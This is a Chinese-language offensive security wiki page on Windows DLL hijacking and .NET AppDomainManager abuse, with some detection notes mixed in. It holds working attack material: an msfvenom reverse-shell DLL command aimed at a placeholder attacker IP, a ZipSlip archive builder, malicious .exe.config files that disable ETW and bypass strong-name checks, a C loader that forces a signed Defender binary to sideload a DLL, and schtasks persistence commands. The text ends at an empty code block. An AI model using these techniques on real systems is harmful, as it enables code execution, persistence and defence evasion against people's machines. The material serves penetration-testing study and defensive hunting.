# <span class="translation-source-anchor" id="dll-hijacking"></span>DLL 劫持

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本信息

DLL 劫持是指操纵受信任的应用程序，使其加载恶意 DLL。这个术语涵盖多种手法，例如 **DLL 伪装、注入和侧载**。它主要用于执行代码、建立持久化，较少用于权限提升。尽管这里重点讨论权限提升，但劫持方法在不同目标下是一致的。

### <span class="translation-source-anchor" id="common-techniques"></span>常见技术

DLL 劫持有多种方法，每种方法的有效性取决于应用程序的 DLL 加载策略：<sup>[[4]](#references)</sup>

1. **DLL 替换**：用恶意 DLL 替换真正的 DLL；也可以使用 DLL 代理来保留原始 DLL 的功能。
2. **DLL 搜索顺序劫持**：利用应用程序的搜索模式，将恶意 DLL 放在合法 DLL 之前的搜索路径中。
3. **幻影 DLL 劫持**：创建恶意 DLL，让应用程序将其作为本来不存在的必需 DLL 加载。
4. **DLL 重定向**：修改 `%PATH%` 等搜索参数或 `.exe.manifest` / `.exe.local` 文件，将应用程序引导至恶意 DLL。
5. **WinSxS DLL 替换**：在 WinSxS 目录中用恶意 DLL 替换合法 DLL；这种方法通常与 DLL 侧载有关。
6. **相对路径 DLL 劫持**：将恶意 DLL 与复制的应用程序一起放在用户可控的目录中，类似于二进制代理执行技术。

应用程序也可以实现 **自己的 DLL 加载器**。高权限进程可能枚举 `Libraries` 或 `Plugins` 等子目录，并将选定的 DLL 传给辅助程序，而不依赖正常的 Windows DLL 搜索顺序。如果另一个账户能够在该特定目录中创建文件，应将其视为值得审查的线索：确认进程身份、该目录的有效 ACL、文件选择规则，以及是否存在可触发的加载操作。可执行文件旁边有一个可写目录，并不能证明该进程会从中加载 DLL。

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>安装后的 PE 导入表嫁接

传统侧载不修改受信任的 PE，而是利用 DLL 名称解析。**导入表嫁接** 则修改受信任程序已经加载的 PE。攻击者添加一个导入描述符，以及指向攻击者控制的 DLL 的相关查找表项和 IAT 表项。当 Windows 递归解析这一依赖项时，会映射新增的 DLL，并在原本合法的进程中运行其初始化代码。这是在磁盘上修改 PE，与通过运行时钩子替换活动 IAT 函数指针不是同一种操作。<sup>[[31]](#references)[[32]](#references)</sup>

被修改的 PE 可以是中间的厂商 DLL，而不是用户或任务计划程序启动的可执行文件。一个可复用的流程是：<sup>[[32]](#references)</sup>

1. 将合法可执行文件及其依赖项复制到攻击者控制的目录。
2. 修改某个依赖项的导入结构，使其引用恶意 DLL，同时保留该依赖项预期的导出和正常行为。
3. 配置自动运行项或计划任务来启动合法可执行文件。加载器先映射被修改的依赖项，再映射新增的导入 DLL。有关任务枚举，请参阅[通过自动运行程序提升权限](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks)。
4. 不要在 `DllMain` 中执行耗时操作；观察到的加载器创建了一个工作线程，并在其中继续进行分阶段解密。

如果厂商软件包本身是干净的，导入表修改发生在安装之后，那么这与发生在厂商侧的供应链攻击不同。应检查暂存目录中的每个模块，而不只是宿主 EXE：将依赖项导入列表和哈希值与已知正常的安装进行比较，验证签名，并调查从 `C:\ProgramData` 等异常可写位置启动的厂商二进制文件。指向此类目录中复制的崩溃报告程序或更新程序的计划任务，是特别有用的排查切入点。<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager 劫持（`<exe>.config` + 攻击者程序集）

传统 DLL 侧载并不是让受信任的 **.NET Framework** 进程加载攻击者代码的唯一方法。如果目标可执行文件是 **托管** 应用程序，CLR 还会读取以该可执行文件命名的 **应用程序配置文件**（例如 `Setup.exe.config`）。该文件可以定义自定义的 **AppDomainManager**。如果配置文件指向放在 EXE 旁边、由攻击者控制的程序集，CLR 就会在 **应用程序的正常代码路径执行之前** 加载它，并在受信任的进程中运行它。<sup>[[24]](#references)</sup>

根据 Microsoft 的 .NET Framework 配置架构，必须同时存在 `<appDomainManagerAssembly>` 和 `<appDomainManagerType>`，才会使用自定义管理器。<sup>[[16]](#references)[[17]](#references)</sup>

最简配置：

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

最简管理器：

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

实用说明：
- 这是一种 **.NET Framework 特有的** 技术手法。它依赖 CLR 配置解析，而不是 Win32 DLL 搜索顺序。
- 宿主必须确实是 **托管 EXE**。快速排查方法：运行 `sigcheck -m target.exe`、`corflags target.exe`，或检查 PE 元数据中是否存在 **CLR Runtime Header**。
- 配置文件名必须与可执行文件名完全匹配（`<binary>.config`），而且通常位于 **EXE 旁边**。
- 这种方法适用于 **已签名的 Microsoft 或供应商二进制文件**，因为受信任的 EXE 保持不变，而恶意托管程序集会在其进程内执行。
- 如果你已经拥有可写的安装程序或更新目录，可以将 AppDomainManager 劫持用作 **第一阶段**，后续阶段再使用经典 DLL 侧载或反射式加载。

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>将已签名的 AppDomainManager 类型用作配置文件利用组件

上文常见的 AppDomainManager 配置劫持会指向攻击者的程序集。另一种 .NET Framework 路径使用一个与宿主一起放置或能通过其他方式解析到的 **已签名程序集**；其中的管理器类型会读取攻击者控制的伴随数据。攻击者仍需控制托管宿主旁边的 `.exe.config` 和次要文件；所选程序集带有签名，并不意味着其配置输入是安全的。该配置机制是 AppDomainManager 的既有行为，而下述已签名类型的串联利用是在 NetamLoader 分析中观察到的。<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

在这条利用链中，配置会从 `Microsoft.HostIntegration.Connectors` 中选用 `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration`。初始化时，它会在应用程序目录中查找 `fabric.config`。一个 `customType` 条目指定 `System.Resources.ResXResourceSet`，并将 `Resources.resx` 作为其构造函数参数，从而在无需提供攻击者自行构建的管理器 DLL 的情况下触达资源解析器。这要求目标能够解析 AppFabric 相关的已签名程序集以及所指定的框架类；它并非所有托管 EXE 都具备的通用特性。<sup>[[35]](#references)</sup> 配置了 AppDomainManager 的应用程序还必须具有完全信任权限；否则 CLR 会抛出 `TypeLoadException`。<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` 的内容是反序列化接收点，而不只是一个数据文件；参见 [从 RESX 到 BinaryFormatter 和 XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)。在所报告的阶段中，XAML 加载器还从 **转换为小写的完整宿主命令行** 的 SHA-256 哈希中派生其 AES 密钥，并将解码后数据的前 16 个字节用作 IV。因此，使用不同的命令行重放这些文件，会在加载下一个 XAML 之前导致解密失败。<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>将 AppDomainManager 用作下载器和计划任务引导程序

一种实际的入侵模式是将受信任的托管 EXE 与恶意 `*.config` 文件及恶意 AppDomainManager DLL 配合使用；该 DLL 仅充当一个 **小型引导程序**：<sup>[[25]](#references)</sup>

1. 用户从 `%USERPROFILE%\Downloads` 等看起来可信的位置启动已签名的 .NET 安装程序或更新程序。
2. 相邻的配置文件使 CLR 在合法应用程序逻辑启动 **之前** 加载攻击者的程序集。
3. 恶意管理器执行 **路径检查**（例如，仅当宿主 EXE 从 `Downloads` 运行时才继续，并且仅允许第二阶段从 `%LOCALAPPDATA%` 运行）。
4. 如果检查通过，它会将真正的载荷下载到 `%LOCALAPPDATA%\PerfWatson2.exe` 等用户可写路径，并通过计划任务建立持久化。

这一变体值得关注的原因：
- 已签名的宿主 EXE 保持不变，因此仅对主二进制文件计算哈希的初步排查可能会漏掉这次入侵。
- 简单的 **基于路径的反分析措施** 很常见：将 ZIP/EXE/DLL 组合移到 Desktop、Temp 或沙箱路径，可能会按攻击者的设计中断执行链。
- 第一阶段 AppDomainManager DLL 可以保持体积小、产生的可疑迹象少，而真正的植入程序则在之后获取。

这种模式中经常出现的最简持久化示例：

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

注意：
- ` /rl highest` 表示该用户或会话**可用的最高权限级别**；它本身并不保证提权至 SYSTEM。
- 尽管操作者经常将两者串联使用，但这一技术通常更适合归类为**通过滥用 .NET 配置实现执行和持久化**，而不是传统的缺失 DLL 搜索顺序劫持。

检测线索：
- 从 **ZIP 解压路径**、`Downloads`、`%TEMP%` 或其他用户可写文件夹启动的已签名 .NET 可执行文件，且旁边存在**位于同一目录的** `<exe>.config`。
- 新建的计划任务，其操作指向 `%LOCALAPPDATA%`、`%APPDATA%` 或 `Downloads`，且任务名称模仿浏览器或厂商的更新程序。
- 生命周期很短的托管引导进程：立即下载另一个 EXE，然后启动 `schtasks.exe`。
- 除非可执行文件路径与预期的用户配置文件目录匹配，否则会提前退出的样本。

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>劫持现有计划任务以重新启动旁加载链

在寻找持久化机制时，不要只关注**创建新任务**。一些入侵团伙会等到合法安装程序创建**正常的更新任务**后，再**改写任务操作**，使现有任务的名称、作者和触发器在防御人员看来仍然熟悉。

可复用的操作流程：
1. 安装并运行合法软件，找出它通常会创建的任务。
2. 导出任务 XML，记录当前的 `<Exec><Command>` / `<Arguments>` 值。<sup>[[23]](#references)</sup>
3. 只替换任务操作，使任务从用户可写的暂存目录启动你的**可信宿主 EXE**，再由该 EXE 通过旁加载或 AppDomain 加载真正的载荷。
4. 使用相同的任务名称重新注册，而不是创建一个显眼的新持久化工件。

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

为什么它更隐蔽：
- 任务名称仍然可以看起来合法（例如某个供应商的更新程序）。
- 它由 **Task Scheduler 服务**启动，因此父进程和祖先进程验证通常看到的是预期的任务调度链，而不是 `explorer.exe`。
- 只搜寻**新任务名称**的 DFIR 团队可能会漏掉这样的任务：其注册信息早已存在，但其操作现在指向 `%LOCALAPPDATA%`、`%APPDATA%` 或其他攻击者可控的路径。

快速排查切入点：
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- 将 `C:\Windows\System32\Tasks\*` 中的 XML 和 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` 中的元数据与基线进行比较。
- 当一个**看起来像供应商更新程序的任务**从**用户可写目录**执行，或启动一个旁边放有 `*.config` 文件的 .NET EXE 时发出警报。

> [!TIP]
> 如需查看在 DLL 侧载基础上叠加 HTML 暂存、AES-CTR 配置和 .NET 植入程序的分步攻击链，请参阅以下工作流程。

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>将侧载阶段绑定到服务命令行

侧载的 DLL 可能不仅要求预期的宿主 EXE 和 DLL 名称。Mandiant 描述过一种加载器，它将载荷解密与命令行参数及其宿主可执行文件的名称绑定。<sup>[[33]](#references)</sup> 在后来一条以服务为支撑的攻击链中，一个被复制的合法宿主加载了相邻的 `mscoree.dll`；该 DLL 导出了 `LockClrVersion`，并且只有在根据服务参数和宿主可执行文件的基本名称派生出 AES-128 密钥后，才会解密其内嵌阶段。每项输入都被截断或用 NUL 填充至 16 字节；逐字节计算的密钥为 `argument XOR embedded_key XOR executable_basename`，随后使用不带填充的 AES-CBC 解密载荷。即使 DLL 仍会加载，只要重命名宿主或启动时未提供预期参数，密钥就会改变，从而使这一阶段无法解密。在复现或分析这一变体时，请保留完全一致的命令行参数和基本名称。<sup>[[34]](#references)</sup>

这是**叠加在普通 DLL 侧载之上的载荷门控**，本身并不是新的 DLL 搜索顺序规则，也不是权限提升原语。服务的安全上下文决定最终的权限级别。[GitHub issue/文件 C2 工作流程](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md)单独记录了后续的传输方式。<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>查找缺失的 DLL

在系统中查找缺失 DLL 最常见的方法是运行 sysinternals 的 [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon)，并**设置**以下 **2 个筛选条件**：

![常见技术 - 查找缺失的 DLL：在系统中查找缺失 DLL 最常见的方法是运行 sysinternals 的 procmon，并设置以下 2 个筛选条件](<../../../images/image (961).png>)

![常见技术 - 查找缺失的 DLL：在系统中查找缺失 DLL 最常见的方法是运行 sysinternals 的 procmon，并设置以下 2 个筛选条件](<../../../images/image (230).png>)

然后只显示**文件系统活动**：

![常见技术 - 查找缺失的 DLL：然后只显示文件系统活动](<../../../images/image (153).png>)

如果要查找**一般情况下缺失的 DLL**，请让它**持续**运行**几秒钟**。\
如果要查找**某个特定可执行文件所缺失的 DLL**，请再设置一个筛选条件，例如 **"Process Name" "contains" `<exec name>`**，然后执行该文件并停止捕获事件。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>利用缺失的 DLL

要提升权限，请寻找**高权限进程试图从你可写入的位置加载的 DLL**。当你控制着搜索顺序排在合法 DLL 所在目录之前的某个目录，或者请求的 DLL 不存在而你能写入某个被搜索的目录时，就可能出现这种情况。

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL 搜索顺序

**在** [**Microsoft 文档**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **中可以找到 DLL 的具体加载方式。**

**Windows 应用程序**按照特定顺序，沿一组**预定义的搜索路径**查找 DLL。DLL 劫持问题发生在恶意 DLL 被有针对性地放入这些目录之一，从而确保它先于真正的 DLL 被加载时。防止这种情况的一种办法是确保应用程序在引用所需 DLL 时使用绝对路径。

你可以在下方查看 **32 位** 系统上的 DLL 搜索顺序：

1. 加载应用程序的目录。
2. 系统目录。使用 [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) 函数获取此目录的路径。(_C:\Windows\System32_)
3. 16 位系统目录。没有可获取此目录路径的函数，但系统仍会搜索它。(_C:\Windows\System_)
4. Windows 目录。使用 [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) 函数获取此目录的路径。
   1. (_C:\Windows_)
5. 当前目录。
6. PATH 环境变量中列出的目录。请注意，这不包括由 **App Paths** 注册表项指定的单个应用程序路径。计算 DLL 搜索路径时不会使用 **App Paths** 项。

以上是启用 **SafeDllSearchMode** 时的**默认**搜索顺序。禁用它后，当前目录会上升到第二位。要禁用此功能，请创建 **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** 注册表值，并将其设为 0（默认启用）。

如果调用 [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) 函数时指定了 **LOAD_WITH_ALTERED_SEARCH_PATH**，搜索会从 **LoadLibraryEx** 正在加载的可执行模块所在目录开始。

最后，DLL 可以通过绝对路径而不是名称加载。在这种情况下，Windows 只在该路径查找 DLL 本身；按名称请求的依赖项仍遵循适用的搜索顺序。

还有其他改变搜索顺序的方法，但这里不作介绍。

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>将任意文件写入串联到缺失 DLL 劫持中

**相关技术：**[利用 oplock 控制的挂载点切换对抗高权限修复操作](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation)。

1. 使用 **ProcMon** 筛选条件（`Process Name` = 目标 EXE、`Path` 以 `.dll` 结尾、`Result` = `NAME NOT FOUND`），收集进程尝试查找但未找到的 DLL 名称。<sup>[[14]](#references)</sup>
2. 如果该二进制文件由**计划任务或服务**运行，将一个使用上述名称之一的 DLL 放入**应用程序目录**（搜索顺序中的第 #1 项），它就会在下次执行时被加载。在一个 .NET 扫描器案例中，进程先在 `C:\samples\app\` 中查找 `hostfxr.dll`，然后才从 `C:\Program Files\dotnet\fxr\...` 加载真正的副本。
3. 构建一个带有任意导出的载荷 DLL（例如反向 shell）：`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`。
4. 如果你掌握的原语是 **ZipSlip 式任意写入**，请制作一个 ZIP，使其中的条目逸出解压目录，从而让 DLL 落入应用程序文件夹：

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. 将归档文件送入受监视的收件箱或共享目录；当计划任务重新启动该进程时，它会加载恶意 DLL，并以服务账户的身份执行你的代码。

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>通过配置将文件放入 DLL 侧载目录

远程获取的**资源配置**，而不仅仅是可执行文件更新清单，也可以决定客户端将下载的文件保存到哪里。在 16.10 之前受影响的 Windows 搜狗输入法版本中，`SGTool.exe --appid=scdreg -update` 通过 HTTP 获取品牌词典的图标配置。响应使用 AES-256-CBC 加密，其密钥和 IV 嵌入在 `SGTool.exe` 中，因此加密并不能验证服务器身份。控制 DNS 解析或 HTTP 响应的攻击者可以提供替换的加密配置。攻击者可以同时修改其中的下载 URL、对应的 `md5` 值以及 `icon` 目标位置字段；校验和验证的是攻击者选定的文件，而不是文件是否来自供应商。<sup>[[36]](#references)</sup>

追踪**配置字段 → 保存的文件 → 执行触发条件**。在这个案例中，伪造的图标条目将一个已签名的可执行文件保存为 `\SogouInput\Components\SogouComMgr.exe`，并将一个 DLL 保存为 `\SogouInput\Components\libcef.dll`。随后安装或加载组件时，替换后的管理器被启动，并加载了相邻的 DLL。另一种方式是，在处理 `-invoke BizCenterComBundle BizCenterCom` 时，合法的管理器可以从带版本号的 `\Components\biz_center\<version_number>\` 目录启动已放置的辅助可执行文件；该辅助程序随后侧载相邻的 DLL。这两条路径不能同时使用：第一条路径会替换第二条路径所需的管理器。两者都可能干扰应用程序，而新的组件版本可能绕过已放置文件的版本目录。代码在组件的上下文中执行，并不会天然获得提升的权限。有关未经身份验证的元数据与校验和所形成的相关信任边界，请参阅[自动更新程序劫持](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system)。<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>通过 RTL_USER_PROCESS_PARAMETERS.DllPath 强制侧载

一种确定性影响新创建进程的 DLL 搜索路径的高级方法是：使用 ntdll 的原生 API 创建进程时，设置 RTL_USER_PROCESS_PARAMETERS 中的 DllPath 字段。通过在此处指定攻击者控制的目录，可以迫使按名称解析导入 DLL 的目标进程（未使用绝对路径，也未使用安全加载标志）从该目录加载恶意 DLL。

核心思路
- 使用 RtlCreateProcessParametersEx 构建进程参数，并提供指向你所控制文件夹的自定义 DllPath（例如，你的投放程序或解包程序所在的目录）。
- 使用 RtlCreateUserProcess 创建进程。当目标二进制文件按名称解析 DLL 时，加载器会在解析过程中查询所提供的 DllPath，因此即使恶意 DLL 不与目标 EXE 位于同一目录，也能可靠地实现侧载。

注意事项与限制
- 这会影响正在创建的子进程；它不同于只影响当前进程的 SetDllDirectory。
- 目标必须按名称导入 DLL 或通过 LoadLibrary 加载 DLL（未使用绝对路径，也未使用 LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories）。
- 无法劫持 KnownDLLs 和硬编码的绝对路径。转发导出和 SxS 可能改变搜索优先级。

最简 C 示例（ntdll、宽字符串、简化的错误处理）：

<details>
<summary>完整 C 示例：通过 RTL_USER_PROCESS_PARAMETERS.DllPath 强制 DLL 侧载</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

实际使用示例
- 将恶意 xmllite.dll（导出所需函数或将调用代理到真正的 DLL）放入你的 DllPath 目录。
- 使用上述技术启动一个已知会按名称查找 xmllite.dll 的签名二进制文件。加载器通过提供的 DllPath 解析导入项，并侧载你的 DLL。

已在真实攻击中观察到，这种技术被用于构建多阶段侧载链：初始启动器投放一个辅助 DLL，随后该 DLL 使用自定义 DllPath 启动一个由 Microsoft 签名、可被劫持的二进制文件，迫使其从暂存目录加载攻击者的 DLL。<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>通过 `.exe.config` 劫持 .NET AppDomainManager

对于 **.NET Framework** 目标，可以通过滥用应用程序旁边的 **`.exe.config`** 文件，在 **`Main()` 之前** 完成侧载，而无需修补内存。攻击者不再仅仅依赖 Win32 DLL 搜索顺序，而是将合法的 .NET EXE 与恶意配置文件及一个或多个由攻击者控制的程序集放在一起。

该攻击链的运作方式：<sup>[[15]](#references)[[22]](#references)</sup>
1. 宿主 EXE 启动，**CLR 读取 `<exe>.config`**。
2. 配置文件设置 **`<appDomainManagerAssembly>`** 和 **`<appDomainManagerType>`**，使运行时实例化一个由攻击者控制的 `AppDomainManager`。
3. 恶意管理器在可信宿主进程内获得 **`Main()` 之前的执行机会**。
4. 同一个配置文件还可以强制 CLR 优先解析本地程序集（例如 `InitInstall.dll`、`Updater.dll`、`uevmonitor.dll`），并且无需内联修补即可削弱运行时验证或遥测。

攻击活动中常见的模式（具体嵌套结构可能因指令或 CLR 版本而异）：

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

为什么这很有用：
- **`<probing privatePath="."/>`** 将程序集解析限制在应用程序目录，使该文件夹成为可预测的侧载位置。<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** 使执行流程在合法应用程序逻辑运行之前、CLR 初始化期间转入攻击者代码。<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** 可以让完全信任的应用程序加载未签名或遭篡改的程序集，而不会因强名称验证失败而报错。<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** 避免发布者策略将程序集重定向到较新版本。<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** 使运行时选择更加可预测。<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** 尤其值得关注，因为 **CLR 会通过配置禁用自身的 ETW 可见性**，而不是由植入程序在内存中修补 `EtwEventWrite`。

近期活动中观察到的操作模式：
- 阶段 1 投放 `setup.exe`、`setup.exe.config` 和本地程序集。
- 阶段 2 将它们复制到看起来可信的 **AppData 更新** 文件夹，将宿主程序重命名为 `update.exe` 之类的名称，然后通过 **计划任务** 重新启动它。
- 阶段 3 在加载最终的 RAT DLL／导出函数之前，验证执行上下文（例如，父进程是否为任务计划程序预期的 `svchost.exe`）。

排查思路：
- 已签名或以其他方式确认合法的 **.NET 可执行文件**，在用户可写位置运行，且旁边有可疑的 **`.config`** 文件。
- 包含 **`appDomainManagerAssembly`**、**`appDomainManagerType`**、**`probing privatePath="."`**、**`bypassTrustedAppStrongNames`** 或 **`etwEnable enabled="false"`** 的 `.config` 文件。
- 从 **`%LOCALAPPDATA%`** 或应用程序专属的 `\bin\update\` 目录重新启动已重命名更新程序的计划任务。
- 计划任务启动受信任的 .NET 宿主程序，而该程序随即从自身目录加载非供应商程序集的父子进程链。

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windows 文档中关于 DLL 搜索顺序的例外情况

Windows 文档列出了标准 DLL 搜索顺序的某些例外情况：

- 遇到 **名称与已加载到内存中的 DLL 相同的 DLL** 时，系统会跳过常规搜索。它会先检查重定向和清单，然后才默认使用内存中已有的 DLL。**在这种情况下，系统不会搜索该 DLL**。
- 如果某个 DLL 被识别为当前 Windows 版本的 **已知 DLL**，系统会使用它自己的该已知 DLL 版本及其所有依赖 DLL，**不再执行搜索过程**。注册表项 **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** 保存了这些已知 DLL 的列表。
- 如果 **DLL 存在依赖项**，无论最初的 DLL 是否通过完整路径指定，系统搜索这些依赖 DLL 时都会将它们视为仅通过 **模块名称** 指定。

### <span class="translation-source-anchor" id="escalating-privileges"></span>提升权限

**要求**：

- 找出一个以 **不同权限** 运行或即将运行（横向或侧向移动）、且 **缺少某个 DLL** 的进程。
- 确保对 **DLL** 将被 **搜索到的** 某个 **目录** 具有 **写入权限**。该位置可能是可执行文件所在目录，也可能是系统路径中的某个目录。

默认情况下，这些先决条件并不常见：特权可执行文件通常不会缺少 DLL 依赖项，普通用户一般也无法写入系统搜索路径中的目录。配置错误的环境仍可能同时满足这两个条件。\
如果满足这些要求，请查看 [UACME](https://github.com/hfiref0x/UACME) 项目。虽然它的主要目标是绕过 UAC，但其中包含针对特定 Windows 版本的 DLL 劫持 PoC，通常可以将其改造后用于你找到的可写目录。

请注意，你可以通过以下操作 **检查自己对某个文件夹的权限**：<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

并 **检查 PATH 中所有文件夹的权限**：

```bash
